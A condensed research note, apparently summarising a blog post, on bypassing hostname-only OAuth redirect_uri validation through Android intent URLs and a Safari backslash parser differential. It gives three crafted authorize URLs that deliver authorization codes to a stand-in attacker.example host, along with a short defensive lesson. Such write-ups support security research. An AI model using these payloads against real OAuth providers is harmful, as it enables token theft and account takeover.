---
title: "Is Hostname Validation Enough? Exploring Unusual OAuth Attack Vectors"
date: 2026-12-29
source: "https://blog.voorivex.team/is-hostname-validation-enough-unusual-oauth-attack-vectors"
vuln: auth
tags: [oauth, redirect-uri, android, intent, parser-differential, backslash, safari]
---

# Hostname-only OAuth redirect_uri validation bypasses

Pattern: provider validates `new URL(redirect_uri).hostname === "<allowed>"` then redirects to `redirect_uri + "?code=" + code + "&state=" + state` (state raw or `encodeURIComponent`).
Android new intent format (needs raw state to inject `#Intent;`):
```text
http://target/authorize?client_id=<id>&redirect_uri=intent://allowed.example&state=%23Intent;scheme=https://attacker.example/;end
```
Android strips `intent:`, prepends `scheme` + `:` -> `https://attacker.example/://allowed.example?code=...`; allowed host becomes a path, code goes to attacker.
Android old intent format (works with `encodeURIComponent`, where `)` survives and `;` -> `%3B`):
```text
http://target/authorize?client_id=<id>&redirect_uri=intent://allowed.example/%23extras(Sbrowser_fallback_url=https://attacker.example/?c=&state=)
```
The `state` value `)` closes `extras`, so provider-appended `?code=...` lands inside `browser_fallback_url`; no installed handler -> Chrome opens fallback URL.
Backslash parser differential in Safari 3xx `Location`: WHATWG `new URL()` ends host at `\`, RFC 3986 parser ends host only at `/ ? #`.
```text
http://target/authorize?client_id=<id>&redirect_uri=https://allowed.example\@attacker.example/cb
```
Validator reads host `allowed.example`; Safari's Location parser reads username `allowed.example\` and host `attacker.example`; code delivered to attacker.
Neither vector needs an installed attacker app; only a hostname check leaves scheme, path, query, fragment, and parser choice uncontrolled.